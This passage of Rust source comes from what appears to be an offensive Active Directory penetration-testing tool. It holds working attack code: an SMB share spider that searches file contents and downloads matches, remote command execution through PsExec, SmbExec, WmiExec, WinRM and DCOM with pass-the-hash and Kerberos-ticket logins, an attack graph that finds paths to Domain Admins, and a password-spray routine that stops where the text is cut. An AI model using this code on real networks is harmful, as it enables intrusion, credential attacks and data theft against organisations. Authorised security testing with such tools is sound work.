                while let Some((dir, depth)) = queue.pop() {
                    if depth >= max_depth {
                        println!(
                            " {} {} -- {}",
                            "!".yellow().bold(),
                            unc(target.as_str(), share, &dir),
                            format!("depth limit of {max_depth} reached, not descended").dimmed()
                        );
                        continue;
                    }
                    let entries = match smb.list_directory(share, &dir).await {
                        Ok(e) => e,
                        Err(e) => {
                            // A directory that cannot be listed is reported with
                            // the server's own error, not silently skipped -- the
                            // walk is depth-first over the *whole* share, and an
                            // unreadable sub-tree is a finding, not a hiccup.
                            list_errors += 1;
                            if list_errors <= 10 {
                                println!(
                                    " {} {} -- {}",
                                    "!".yellow().bold(),
                                    unc(target.as_str(), share, &dir),
                                    format!("{e}").dimmed()
                                );
                            } else if list_errors == 11 {
                                println!(
                                    "    {} {}",
                                    "!".yellow(),
                                    "further listing failures suppressed".dimmed()
                                );
                            }
                            continue;
                        }
                    };
                    if show_dirs {
                        println!(
                            "    {} {} {}",
                            "[dir]".bright_black(),
                            unc(target.as_str(), share, &dir).cyan(),
                            format!("({} entries)", entries.len()).dimmed()
                        );
                    }
                    for entry in entries {
                        if entry.is_directory {
                            dirs_here += 1;
                            total_dirs += 1;
                            // Sub-folders are always descended: files nested inside
                            // them are the point of the walk, so no directory is
                            // skipped by name, type or age.
                            if queue.len() < 100_000 {
                                queue.push((entry.path.clone(), depth + 1));
                            }
                        } else {
                            files_here += 1;
                            total_files += 1;
                            let name_lower = entry.name.to_lowercase();
                            let matched = ext_list.is_empty()
                                || ext_list
                                    .iter()
                                    .any(|ext| name_lower.ends_with(ext.as_str()));
                            if !matched {
                                continue;
                            }

                            let display_path = format!(
                                "\\\\{}\\{}\\{}",
                                target.cyan(),
                                share.yellow(),
                                entry.path
                            );

                            // Raw server metadata from
                            // FILE_DIRECTORY_INFORMATION: DOS attribute string,
                            // size and last-write time -- the same columns
                            // `smbclient ls` prints -- plus the full UNC path.
                            let mut print_line = format!(
                                " {} {} [{}] {:>12} {}",
                                "".bright_black(),
                                display_path,
                                entry.attribute_string(),
                                human_size(entry.size),
                                entry.modified.as_deref().unwrap_or("-").dimmed()
                            );

                            if content_search {
                                match smb.read_file(share, &entry.path).await {
                                    Ok(data) => {
                                        // Real decoders: Windows policy/registry
                                        // text is UTF-16LE, so a UTF-8-only search
                                        // finds nothing inside it.
                                        let content_lower = decode_text(&data).to_lowercase();
                                        let mut content_hit = false;

                                        if let Some(ref kw) = keyword {
                                            content_hit = content_lower.contains(kw.as_str());
                                        }
                                        if !content_hit && let Some(ref r) = re {
                                            content_hit = r.is_match(&content_lower);
                                        }

                                        if content_hit {
                                            print_line.push_str(&format!(
                                                " {}",
                                                "[MATCH]".green().bold()
                                            ));
                                            content_matches += 1;

                                            if let Some(ref dir) = output_dir {
                                                let safe_name =
                                                    entry.path.replace(['\\', '/', ':'], "_");
                                                let out_path =
                                                    std::path::Path::new(dir).join(&safe_name);
                                                if let Err(e) = std::fs::write(&out_path, &data) {
                                                    print_line.push_str(&format!(
                                                        " {}",
                                                        format!("[dl error: {e}]").red()
                                                    ));
                                                } else {
                                                    downloaded += 1;
                                                }
                                            }
                                            println!("{}", print_line);
                                            total_found += 1;
                                        }
                                    }
                                    Err(e) => {
                                        print_line.push_str(&format!(
                                            " {}",
                                            format!("[read error: {e}]").red()
                                        ));
                                        println!("{}", print_line);
                                    }
                                }
                            } else {
                                println!("{}", print_line);
                                total_found += 1;
                            }
                        }
                    }
                }
                println!(
                    " {} {} -- {} file(s) in {} director(ies)",
                    "+".green(),
                    unc(target.as_str(), share, "").cyan(),
                    files_here,
                    dirs_here
                );
            }

            if list_errors > 0 {
                banner::print_warn(&format!(
                    "{list_errors} director(ies) could not be listed (permission denied or \
                     removed during the walk)"
                ));
            }

            if total_found == 0 {
                banner::print_warn(&format!(
                    "No file found -- {total_files} file(s) and {total_dirs} director(ies) were \
                     walked across {shares_walked} share(s)"
                ));
            } else {
                let mut summary = format!("Spider found {} matching file(s)", total_found);
                summary.push_str(&format!(
                    " out of {} walked across {} share(s)",
                    total_files, shares_walked
                ));
                if content_matches > 0 {
                    summary.push_str(&format!(", {} content matches", content_matches));
                }
                if downloaded > 0 {
                    summary.push_str(&format!(
                        ", {} downloaded to {}",
                        downloaded,
                        output_dir.as_deref().unwrap_or(".").cyan()
                    ));
                }
                banner::print_success(&summary);
            }
        }
        SmbAction::Get { target, path } => {
            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };
            // Parse share and path from the path string (e.g. "C$/Users/file.txt")
            let Some((share, remote_path)) = split_share_path(&path) else {
                return 1;
            };
            match smb.read_file(share, remote_path).await {
                Ok(data) => {
                    let filename = std::path::Path::new(remote_path)
                        .file_name()
                        .unwrap_or_default()
                        .to_string_lossy()
                        .to_string();
                    let local_path = format!("./{}", filename);
                    match std::fs::write(&local_path, &data) {
                        Ok(_) => {
                            banner::print_success(&format!(
                                "Downloaded {} bytes to {}",
                                data.len(),
                                local_path
                            ));
                        }
                        Err(e) => {
                            banner::print_fail(&format!("Failed to write local file: {}", e));
                            return 1;
                        }
                    }
                }
                Err(e) => {
                    let err_msg = e.to_string();
                    banner::print_fail(&format!("Download failed: {}", err_msg));
                    if err_msg.contains("STATUS_OBJECT_PATH_NOT_FOUND")
                        || err_msg.contains("0xC000003A")
                        || err_msg.contains("not found")
                    {
                        println!(
                            " {} The remote file was not found. Common causes:",
                            "!".bright_black()
                        );
                        println!(
                            "   - File does not exist (check path with {})",
                            "ovt smb ls <target> <share>".yellow()
                        );
                        println!(
                            "   - LSASS sandbox: WS2025 blocks cmd.exe file creation from services"
                        );
                        println!(
                            "   - Path uses backslashes -- use forward slashes: C$/path/file.txt"
                        );
                    } else if err_msg.contains("STATUS_ACCESS_DENIED")
                        || err_msg.contains("0xC0000022")
                    {
                        println!(
                            " {} Access denied. Ensure you are using admin credentials \
                             (Administrator, Domain Admin, etc.)",
                            "!".bright_black()
                        );
                    }
                    return 1;
                }
            }
        }
        SmbAction::Ls { target, path } => {
            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };
            let Some((share, remote_path)) = split_share_path(&path) else {
                return 1;
            };
            match smb.list_directory(share, remote_path).await {
                Ok(entries) => {
                    println!(
                        " {} Listing \\\\{}\\{}\\{} ({})\n",
                        ">".bright_black(),
                        target.cyan(),
                        share.yellow(),
                        remote_path,
                        format!("{} entries", entries.len()).dimmed()
                    );
                    let mut dirs = 0u32;
                    let mut files = 0u32;
                    for e in &entries {
                        if e.is_directory {
                            println!(" {}  {}/", "[DIR]".cyan().bold(), e.name.cyan());
                            dirs += 1;
                        } else {
                            println!(" {}  {} ({} bytes)", "     ".bright_black(), e.name, e.size);
                            files += 1;
                        }
                    }
                    banner::print_success(&format!("{} directories, {} files", dirs, files));
                }
                Err(e) => {
                    banner::print_fail(&format!("List failed: {}", e));
                    return 1;
                }
            }
        }
        SmbAction::Rm { target, path } => {
            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };
            let Some((share, remote_path)) = split_share_path(&path) else {
                return 1;
            };
            match smb.delete_file(share, remote_path).await {
                Ok(_) => {
                    banner::print_success(&format!(
                        "Deleted \\\\{}\\{}\\{}",
                        target, share, remote_path
                    ));
                }
                Err(e) => {
                    banner::print_fail(&format!("Delete failed: {}", e));
                    return 1;
                }
            }
        }
        SmbAction::Mkdir { target, path } => {
            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };
            let Some((share, remote_path)) = split_share_path(&path) else {
                return 1;
            };
            match smb.create_dir(share, remote_path).await {
                Ok(_) => {
                    banner::print_success(&format!(
                        "Created directory \\\\{}\\{}\\{}",
                        target, share, remote_path
                    ));
                }
                Err(e) => {
                    banner::print_fail(&format!("Create dir failed: {}", e));
                    return 1;
                }
            }
        }
        SmbAction::Shell {
            target,
            share,
            path,
            commands,
            quiet,
        } => {
            let session = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };

            // smbclient semantics: the shell opens directly on a share.
            let chosen =
                commands::smb_shell::SmbShell::choose_share(&session, share.as_deref()).await;
            if !quiet {
                banner::print_success(&format!(r"SMB shell on \\{}\{}", target, chosen));
                if share.is_none() {
                    banner::print_info(&format!(
                        "Auto-selected share '{}' -- use 'use <share>' to switch",
                        chosen
                    ));
                }
                banner::print_info("Type 'help' for the smbclient-compatible command list");
            }

            let cwd = path.clone().unwrap_or_default();
            let mut shell = commands::smb_shell::SmbShell::new(session, &target, &chosen, &cwd);
            shell.set_quiet(quiet);

            let result = match &commands {
                Some(script) => shell.run_script(script).await,
                None => shell.run().await,
            };
            return match result {
                Ok(()) => 0,
                Err(e) => {
                    banner::print_fail(&format!("SMB shell: {}", e));
                    1
                }
            };
        }
        SmbAction::SignDiag { target } => {
            let session = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };
            match session.signing_diagnostics().await {
                Some(d) => {
                    println!();
                    println!("{}", "SMB2 signing diagnostics".bold());
                    println!(r"  target                 : \\{}", target);
                    println!("  dialect                : 0x{:04X}", d.dialect);
                    println!(
                        "  cipher                 : {} (id=0x{:04X})",
                        d.cipher, d.cipher_id
                    );
                    println!("  signing required       : {}", d.signing_required);
                    println!(
                        "  detected variant       : {}",
                        d.detected_variant
                            .map(|v| v.name().to_string())
                            .unwrap_or_else(|| "<not yet probed>".to_string())
                    );
                    println!("  cipher-predicted       : {}", d.expected_variant.name());
                    println!(
                        "  exported session key   : {}",
                        hex::encode(&d.exported_session_key)
                    );
                    match &d.preauth_hash {
                        Some(h) => println!("  preauth hash (sha512)  : {}", hex::encode(h)),
                        None => println!("  preauth hash (sha512)  : <none>"),
                    }
                    println!();
                    println!("  Candidate signing keys (compare with the known-good client):");
                    for (variant, key) in &d.candidate_keys {
                        println!("    {:<28} {}", variant.name(), hex::encode(key));
                    }
                    println!();
                    banner::print_info(
                        "Impacket reference: KDF_CounterMode(exported_session_key, \"SMBSigningKey\x00\", preauth_hash, 128)",
                    );
                }
                None => {
                    banner::print_fail(
                        "No pure-Rust SMB2 session on this platform -- signing diagnostics need the built-in client",
                    );
                    return 1;
                }
            }
            return 0;
        }
        SmbAction::Put {
            target,
            local,
            remote,
        } => {
            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };
            let data = match std::fs::read(&local) {
                Ok(d) => d,
                Err(e) => {
                    banner::print_fail(&format!("Cannot read {}: {}", local, e));
                    return 1;
                }
            };
            let Some((share, remote_path)) = split_share_path(&remote) else {
                return 1;
            };
            match smb.write_file(share, remote_path, &data).await {
                Ok(_) => {
                    banner::print_success(&format!(
                        "Uploaded {} bytes to \\\\{}\\{}\\{}",
                        data.len(),
                        target,
                        share,
                        remote_path
                    ));
                }
                Err(e) => {
                    banner::print_fail(&format!("Upload failed: {}", e));
                    return 1;
                }
            }
        }
    }
    0
}

// cmd_exec
async fn cmd_exec(
    cli: &Cli,
    method: ExecMethod,
    target: &str,
    command: &str,
    target_ip: Option<&str>,
) -> i32 {
    // Use target_ip for SMB connections if provided (bypasses DNS resolution)
    let smb_target = target_ip.unwrap_or(target);
    banner::print_module_banner("EXECUTION");
    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };

    // DCOMexec does not require an SMB channel; dispatch directly.
    if matches!(method, ExecMethod::Dcom) {
        return commands_impl::cmd_dcomexec(
            cli,
            target,
            command,
            "",
            DcomExecMethod::Mmc20Application,
            30000,
        )
        .await;
    }

    println!(
        "{} {} on {} via {:?}",
        "!".bright_black(),
        command.yellow(),
        target.cyan(),
        method
    );

    // Connect via SMB -- handle password, hash, and ticket auth
    let smb = match &creds.auth {
        auth::AuthData::KerberosTicket(ticket_path) => {
            // Load the Kerberos ticket from ccache/kirbi file
            let ticket = match overthrone_core::proto::smb::KerberosTicket::from_kirbi(ticket_path)
            {
                Ok(t) => t,
                Err(e) => {
                    banner::print_fail(&format!(
                        "Failed to load Kerberos ticket from {}: {}",
                        ticket_path, e
                    ));
                    return 1;
                }
            };
            println!(
                " {} Loading Kerberos ticket from {}",
                "[*]".bright_black(),
                ticket_path.cyan()
            );
            overthrone_core::proto::smb::SmbSession::connect_with_ticket(
                smb_target,
                &creds.domain,
                &creds.username,
                ticket,
            )
            .await
        }
        auth::AuthData::NtlmHash(hash) => {
            overthrone_core::proto::smb::SmbSession::connect_with_hash(
                smb_target,
                &creds.domain,
                &creds.username,
                hash,
            )
            .await
        }
        auth::AuthData::Password(pass) => {
            overthrone_core::proto::smb::SmbSession::connect(
                smb_target,
                &creds.domain,
                &creds.username,
                pass,
            )
            .await
        }
    };

    let smb = match smb {
        Ok(s) => s,
        Err(e) => {
            banner::print_fail(&format!("SMB connect failed: {}", e));
            return 1;
        }
    };

    // Dispatch to the appropriate execution method -- normalize to (success, output_string)
    use overthrone_core::exec::{psexec, smbexec, wmiexec};
    let exec_result: Result<(bool, String), overthrone_core::OverthroneError> = match method {
        ExecMethod::PsExec => {
            let cfg = psexec::PsExecConfig {
                command: command.to_string(),
                ..Default::default()
            };
            psexec::execute(&smb, &cfg)
                .await
                .map(|r| (r.success, r.output.unwrap_or_default()))
        }
        ExecMethod::SmbExec => smbexec::exec_command(&smb, command)
            .await
            .map(|r| (r.success, r.output)),
        ExecMethod::WmiExec => wmiexec::exec_command(&smb, command)
            .await
            .map(|r| (r.success, r.output)),
        ExecMethod::WinRm => {
            // WinRM uses HTTP/WSMAN -- no SMB session needed, dispatch via WinRM executor
            use overthrone_core::exec::{ExecCredentials, RemoteExecutor, winrm::WinRmExecutor};
            let exec_creds = ExecCredentials {
                domain: creds.domain.clone(),
                username: creds.username.clone(),
                password: creds.password().unwrap_or("").to_string(),
                nt_hash: creds.nthash().map(|h| h.to_string()),
            };
            let executor = WinRmExecutor::new(exec_creds);
            match executor.execute(smb_target, command).await {
                Ok(output) => {
                    let combined = if output.stderr.is_empty() {
                        output.stdout
                    } else {
                        format!("{}\n{}", output.stdout, output.stderr)
                    };
                    let success = output.exit_code.is_none_or(|c| c == 0);
                    Ok((success, combined))
                }
                Err(e) => Err(overthrone_core::OverthroneError::ExecSimple(
                    format!("WinRM execution failed: {}", e),
                )),
            }
        }
        ExecMethod::Auto => {
            // Try all methods in order of reliability: SmbExec -> PsExec -> WmiExec -> WinRM
            // SmbExec: most reliable, uses SCM pipe directly
            // PsExec: classic, creates a service
            // WmiExec: uses DCOM/WMI, good when SCM is monitored
            // WinRM: HTTP-based fallback, doesn't depend on SMB (works when SMB2 signing fails)
            let try_winrm = || async {
                use overthrone_core::exec::{ExecCredentials, RemoteExecutor, winrm::WinRmExecutor};
                let exec_creds = ExecCredentials {
                    domain: creds.domain.clone(),
                    username: creds.username.clone(),
                    password: creds.password().unwrap_or("").to_string(),
                    nt_hash: creds.nthash().map(|h| h.to_string()),
                };
                let executor = WinRmExecutor::new(exec_creds);
                match executor.execute(smb_target, command).await {
                    Ok(output) => {
                        let combined = if output.stderr.is_empty() {
                            output.stdout
                        } else {
                            format!("{}\n{}", output.stdout, output.stderr)
                        };
                        let success = output.exit_code.is_none_or(|c| c == 0);
                        Ok((success, combined))
                    }
                    Err(e) => Err(overthrone_core::OverthroneError::ExecSimple(
                        format!("WinRM execution failed: {}", e),
                    )),
                }
            };

            match smbexec::exec_command(&smb, command).await {
                Ok(r) if r.output.trim().is_empty() && !r.success => {
                    // SmbExec returned empty output — try PsExec
                    tracing::debug!("Auto-exec: SmbExec returned empty, trying PsExec");
                    let cfg = psexec::PsExecConfig {
                        command: command.to_string(),
                        ..Default::default()
                    };
                    match psexec::execute(&smb, &cfg).await {
                        Ok(r) => Ok((r.success, r.output.unwrap_or_default())),
                        Err(_) => {
                            // PsExec failed too — try WmiExec
                            tracing::debug!("Auto-exec: PsExec failed, trying WmiExec");
                            match wmiexec::exec_command(&smb, command).await {
                                Ok(r) => Ok((r.success, r.output)),
                                Err(_) => {
                                    // All SMB methods failed — try WinRM (HTTP-based)
                                    tracing::debug!("Auto-exec: All SMB methods failed, trying WinRM");
                                    try_winrm().await
                                }
                            }
                        }
                    }
                }
                Ok(r) => Ok((r.success, r.output)),
                Err(_) => {
                    let cfg = psexec::PsExecConfig {
                        command: command.to_string(),
                        ..Default::default()
                    };
                    match psexec::execute(&smb, &cfg).await {
                        Ok(r) => Ok((r.success, r.output.unwrap_or_default())),
                        Err(_) => {
                            tracing::debug!("Auto-exec: PsExec failed, trying WmiExec");
                            match wmiexec::exec_command(&smb, command).await {
                                Ok(r) => Ok((r.success, r.output)),
                                Err(_) => {
                                    // All SMB methods failed — try WinRM (HTTP-based)
                                    tracing::debug!("Auto-exec: All SMB methods failed, trying WinRM");
                                    try_winrm().await
                                }
                            }
                        }
                    }
                }
            }
        }
        ExecMethod::Dcom => {
            Err(overthrone_core::OverthroneError::Exec {
                target: String::new(),
                reason: "DCOM execution should be dispatched before SMB connection (use --method dcom with --target)".to_string(),
            })
        }
    };

    match exec_result {
        Ok((success, output)) => {
            if !output.is_empty() {
                println!();
                println!("{}", output);
                println!();
                banner::print_success(&format!(
                    "Command executed successfully ({} bytes of output)",
                    output.len()
                ));
            } else if success {
                banner::print_success("Command executed (no output returned)");
                println!(
                    "  {} Tip: The command may have run but produced no stdout. \
                     If this is unexpected, the sandbox may be blocking output file creation.",
                    "!".bright_black()
                );
            } else {
                banner::print_fail("Command executed but returned failure status");
                println!(
                    "  {} The remote service started but the command may have failed or \
                     produced no output. Check if the target has SMB signing issues or \
                     sandbox restrictions.",
                    "!".bright_black()
                );
            }
            0
        }
        Err(e) => {
            banner::print_fail(&format!("Execution failed: {}", e));
            1
        }
    }
}

// cmd_graph
async fn cmd_graph(cli: &Cli, graph_file: Option<&str>, action: GraphAction) -> i32 {
    banner::print_module_banner("ATTACK GRAPH");

    let default_path = "attack_graph.json";

    match action {
        GraphAction::Build => {
            println!(
                "{}",
                "Building attack graph from LDAP enumeration...".bright_black()
            );

            // Require DC + creds for Build
            let domain = match require_dc_only_creds(cli) {
                Ok(d) => d,
                Err(e) => return e,
            };
            let dc = match require_dc(cli) {
                Ok(d) => d,
                Err(e) => return e,
            };
            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };

            let password = creds.password().unwrap_or("");
            println!(
                " {} Connecting to {} as {}\\{}...",
                ">".bright_black(),
                dc.cyan(),
                domain.cyan(),
                creds.username.cyan()
            );

            let mut session = match overthrone_core::proto::ldap::LdapSession::connect(
                &dc,
                &domain,
                &creds.username,
                password,
                false,
            )
            .await
            {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("LDAP connection failed: {}", e));
                    return 1;
                }
            };

            println!(" {} Running full domain enumeration...", ">".bright_black());
            let enumeration = match session.full_enumeration().await {
                Ok(data) => data,
                Err(e) => {
                    banner::print_fail(&format!("Enumeration failed: {}", e));
                    let _ = session.disconnect().await;
                    return 1;
                }
            };
            let _ = session.disconnect().await;

            println!(
                " {} Users: {}, Computers: {}, Groups: {}, Trusts: {}",
                ">".bright_black(),
                enumeration.users.len().to_string().green(),
                enumeration.computers.len().to_string().green(),
                enumeration.groups.len().to_string().green(),
                enumeration.trusts.len().to_string().green(),
            );

            let mut graph = AttackGraph::new();
            graph.ingest_enumeration(&enumeration);

            let output_path = graph_file.unwrap_or(default_path);
            let json = match graph.export_json() {
                Ok(j) => j,
                Err(e) => {
                    banner::print_fail(&format!("Failed to export graph: {}", e));
                    return 1;
                }
            };
            if let Err(e) = std::fs::write(output_path, &json) {
                banner::print_fail(&format!("Failed to write {}: {}", output_path, e));
                return 1;
            }

            let stats = graph.stats();
            println!(
                " {} Graph: {} nodes, {} edges",
                ">".bright_black(),
                stats.total_nodes.to_string().green(),
                stats.total_edges.to_string().green(),
            );
            banner::print_success(&format!("Attack graph saved to {}", output_path));
        }

        GraphAction::View { input } => {
            let mut sources = input;
            if sources.is_empty() {
                let resolved_path = graph_file.unwrap_or(default_path);
                let path_obj = std::path::Path::new(resolved_path);

                if !path_obj.exists() {
                    banner::print_fail(&format!(
                        "Graph file not found: {}\n\nUsage:\n overthrone graph view --input <FILE or DIR>\n overthrone graph --file <FILE> view",
                        resolved_path
                    ));
                    return 1;
                }
                // If using default fallback, warn the user
                if graph_file.is_none() {
                    banner::print_info(&format!("Using default graph file: {}", resolved_path));
                }
                sources.push(resolved_path.to_string());
            }

            // Validate that all source files exist before launching the TUI
            for source in &sources {
                if !std::path::Path::new(source).exists() {
                    banner::print_fail(&format!("File not found: {}", source));
                    banner::print_info(
                        "Use --input or --file to specify a valid BloodHound JSON file.",
                    );
                    return 1;
                }
            }

            match tokio::task::spawn_blocking(move || bloodhound_viewer::run(&sources)).await {
                Ok(Ok(())) => {}
                Ok(Err(e)) => {
                    banner::print_fail(&format!("Graph visualizer failed: {}", e));
                    return 1;
                }
                Err(e) => {
                    banner::print_fail(&format!("Graph visualizer thread failed: {}", e));
                    return 1;
                }
            }
        }

        #[cfg(feature = "viewer")]
        GraphAction::Gui { input, port } => {
            // Build sources: prefer explicit input; otherwise prefer graph_file, then docs demo JSON, then fallback
            let sources = if input.is_empty() {
                let resolved_path = graph_file.unwrap_or_else(|| {
                    if std::path::Path::new("docs/bloodhound-hierarchy-demo.json").exists() {
                        "docs/bloodhound-hierarchy-demo.json"
                    } else {
                        default_path
                    }
                });
                if graph_file.is_none() {
                    banner::print_info(&format!("Using default graph file: {}", resolved_path));
                }
                vec![resolved_path.to_string()]
            } else {
                input
            };

            // Flexible existence checks: try the literal path, then try converting backslashes,
            // and finally attempt to canonicalize.
            let mut missing = false;
            for source in &sources {
                let mut found = false;
                let p = std::path::Path::new(source);
                if p.exists() {
                    found = true;
                } else if source.contains('\\') {
                    let alt = source.replace('\\', "/");
                    if std::path::Path::new(&alt).exists() {
                        found = true;
                    }
                }
                if !found && p.canonicalize().map(|c| c.exists()).unwrap_or(false) {
                    found = true;
                }

                if !found {
                    banner::print_fail(&format!("Graph source not found: {}", source));
                    missing = true;
                }
            }
            if missing {
                banner::print_info(
                    "Use --input or --file to specify valid JSON files or directories.",
                );
                return 1;
            }

            let viewer_cfg = overthrone_viewer::ViewerConfig {
                username: None,
                password: None,
                bind_address: Some(std::net::IpAddr::V4(std::net::Ipv4Addr::LOCALHOST)),
                ..Default::default()
            };
            if let Err(e) = overthrone_viewer::launch_with_config(&sources, port, viewer_cfg).await
            {
                banner::print_fail(&format!("Graph GUI failed: {}", e));
                return 1;
            }
        }

        GraphAction::Tree { input } => {
            let mut sources = input;
            if sources.is_empty() {
                let resolved_path = graph_file.unwrap_or(default_path);
                let path_obj = std::path::Path::new(resolved_path);

                if !path_obj.exists() {
                    banner::print_fail(&format!(
                        "Graph file not found: {}\n\nUsage:\n overthrone graph tree --input <FILE or DIR>\n overthrone graph --file <FILE> tree",
                        resolved_path
                    ));
                    return 1;
                }
                if graph_file.is_none() {
                    banner::print_info(&format!("Using default graph file: {}", resolved_path));
                }
                sources.push(resolved_path.to_string());
            }

            for source in &sources {
                if !std::path::Path::new(source).exists() {
                    banner::print_fail(&format!("File not found: {}", source));
                    banner::print_info(
                        "Use --input or --file to specify a valid BloodHound JSON file.",
                    );
                    return 1;
                }
            }

            match tokio::task::spawn_blocking(move || tree_viewer::run(&sources)).await {
                Ok(Ok(())) => {}
                Ok(Err(e)) => {
                    banner::print_fail(&format!("Tree visualizer failed: {}", e));
                    return 1;
                }
                Err(e) => {
                    banner::print_fail(&format!("Tree visualizer thread failed: {}", e));
                    return 1;
                }
            }
        }

        GraphAction::Path { from, to } => {
            let path = graph_file.unwrap_or(default_path);
            let graph = match AttackGraph::from_json_path(path) {
                Ok(g) => g,
                Err(e) => {
                    banner::print_fail(&format!("Failed to load graph from {}: {}", path, e));
                    banner::print_info("Run 'overthrone graph build' first, or use --file <path>");
                    return 1;
                }
            };

            println!(
                " {} Finding path: {} -> {}",
                "".bright_black(),
                from.cyan(),
                to.cyan()
            );

            match graph.shortest_path(&from, &to) {
                Ok(attack_path) => {
                    println!();
                    println!("{}", attack_path);
                    banner::print_success(&format!(
                        "Path found: {} hops, cost {}",
                        attack_path.hop_count, attack_path.total_cost
                    ));
                }
                Err(e) => {
                    banner::print_fail(&format!("No path found: {}", e));
                    return 1;
                }
            }
        }

        GraphAction::PathToDa { from } => {
            let path = graph_file.unwrap_or(default_path);
            let graph = match AttackGraph::from_json_path(path) {
                Ok(g) => g,
                Err(e) => {
                    banner::print_fail(&format!("Failed to load graph from {}: {}", path, e));
                    banner::print_info("Run 'overthrone graph build' first, or use --file <path>");
                    return 1;
                }
            };

            // Extract domain from graph metadata, or guess from the 'from' node
            let domain = graph.metadata().get("domain").cloned().unwrap_or_else(|| {
                // Try to extract domain from "user@DOMAIN" format
                from.split('@').nth(1).unwrap_or("").to_string()
            });

            if domain.is_empty() {
                banner::print_fail(
                    "Cannot determine domain. Ensure graph has domain metadata or use USER@DOMAIN format.",
                );
                return 1;
            }

            println!(
                " {} Finding paths to Domain Admins from {} in {}",
                "".bright_black(),
                from.cyan(),
                domain.cyan()
            );

            let paths = graph.paths_to_da(&from, &domain);
            if paths.is_empty() {
                banner::print_fail("No paths to Domain Admins found");
                return 1;
            }

            println!();
            for (i, attack_path) in paths.iter().enumerate() {
                println!(
                    " {} Path #{} (cost: {}, hops: {})",
                    "->".green(),
                    i + 1,
                    attack_path.total_cost,
                    attack_path.hop_count
                );
                println!("{}", attack_path);
            }
            banner::print_success(&format!("{} path(s) to Domain Admins found", paths.len()));
        }

        GraphAction::Stats => {
            let path = graph_file.unwrap_or(default_path);
            let graph = match AttackGraph::from_json_path(path) {
                Ok(g) => g,
                Err(e) => {
                    banner::print_fail(&format!("Failed to load graph from {}: {}", path, e));
                    banner::print_info("Run 'overthrone graph build' first, or use --file <path>");
                    return 1;
                }
            };

            let stats = graph.stats();
            println!();
            println!(" === Graph Statistics ===");
            println!(" Total nodes: {}", stats.total_nodes);
            println!(" Users: {}", stats.users);
            println!(" Computers: {}", stats.computers);
            println!(" Groups: {}", stats.groups);
            println!(" Domains: {}", stats.domains);
            println!(" GPOs: {}", stats.gpos);
            println!(" OUs: {}", stats.ous);
            println!(" Cert Templates: {}", stats.cert_templates);
            println!(" Total edges: {}", stats.total_edges);

            let hvt = graph.high_value_targets(10);
            if !hvt.is_empty() {
                println!();
                println!(" High-Value Targets:");
                for (name, node_type, degree) in &hvt {
                    println!(" {} ({:?}) - degree {}", name, node_type, degree);
                }
            }
            banner::print_success("Graph statistics displayed");
        }

        GraphAction::Export { output, bloodhound } => {
            let path = graph_file.unwrap_or(default_path);
            let graph = match AttackGraph::from_json_path(path) {
                Ok(g) => g,
                Err(e) => {
                    banner::print_fail(&format!("Failed to load graph from {}: {}", path, e));
                    banner::print_info("Run 'overthrone graph build' first, or use --file <path>");
                    return 1;
                }
            };

            let json = if bloodhound {
                println!(
                    " {} Exporting in BloodHound-compatible format...",
                    "".bright_black()
                );
                graph.export_bloodhound()
            } else {
                println!(
                    " {} Exporting in Overthrone JSON format...",
                    "".bright_black()
                );
                graph.export_json()
            };

            match json {
                Ok(data) => {
                    if let Err(e) = std::fs::write(&output, &data) {
                        banner::print_fail(&format!("Failed to write {}: {}", output, e));
                        return 1;
                    }
                    banner::print_success(&format!(
                        "Graph exported to {} ({} bytes)",
                        output,
                        data.len()
                    ));
                }
                Err(e) => {
                    banner::print_fail(&format!("Export failed: {}", e));
                    return 1;
                }
            }
        }
    }
    0
}

// cmd_spray
#[cfg(feature = "hunter")]
#[allow(clippy::too_many_arguments)]
async fn cmd_spray(
    cli: &Cli,
    password: &str,
    userlist: Option<&str>,
    user_pass_list: Option<&str>,
    use_ldap: bool,
    delay: u64,
    jitter: u64,
    _concurrency: usize,
) -> i32 {
    let _ = crate::loot::ensure_loot_dir();
    banner::print_module_banner("PASSWORD SPRAY");

    let domain = match require_dc_only_creds(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };
    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };

    // If --user-pass-list is provided, load user:pass pairs and spray each
    if let Some(upl_path) = user_pass_list {
        match std::fs::read_to_string(upl_path) {
            Ok(content) => {
                let pairs: Vec<(String, String)> = content
                    .lines()
                    .filter_map(|line| {
                        let line = line.trim().to_string();
                        if line.is_empty() || line.starts_with('#') {
                            return None;
                        }
                        // Support user:pass and user:ntlm_hash
                        let idx = line.find(':')?;
                        let (user, cred) = (&line[..idx], &line[idx + 1..]);
                        Some((user.to_string(), cred.to_string()))
                    })
                    .collect();

                if pairs.is_empty() {
                    banner::print_fail("No valid user:pass pairs found in file");
                    return 1;
                }

                println!(
                    "{} Spraying {} user:pass pairs against {}",
                    "".bright_black(),
                    pairs.len(),
                    domain.cyan()
                );

                let mut valid_creds = Vec::new();
                for (user, cred) in &pairs {
                    use overthrone_core::proto::kerberos;
                    let res = kerberos::request_tgt(&dc, &domain, user, cred, false).await;
                    match res {
                        Ok(_) => {
                            banner::print_success(&format!("{}:{}", user, cred));
                            valid_creds.push(format!("{}:{}", user, cred));
                        }
                        Err(e) => {
                            let msg = format!("{}", e);
                            if msg.contains("LOCKED") || msg.contains("KDC_ERR_KEY_EXPIRED") {
                                banner::print_warn(&format!("{} -- LOCKED OUT", user));
                            }
                        }
                    }
                    // Small delay between attempts
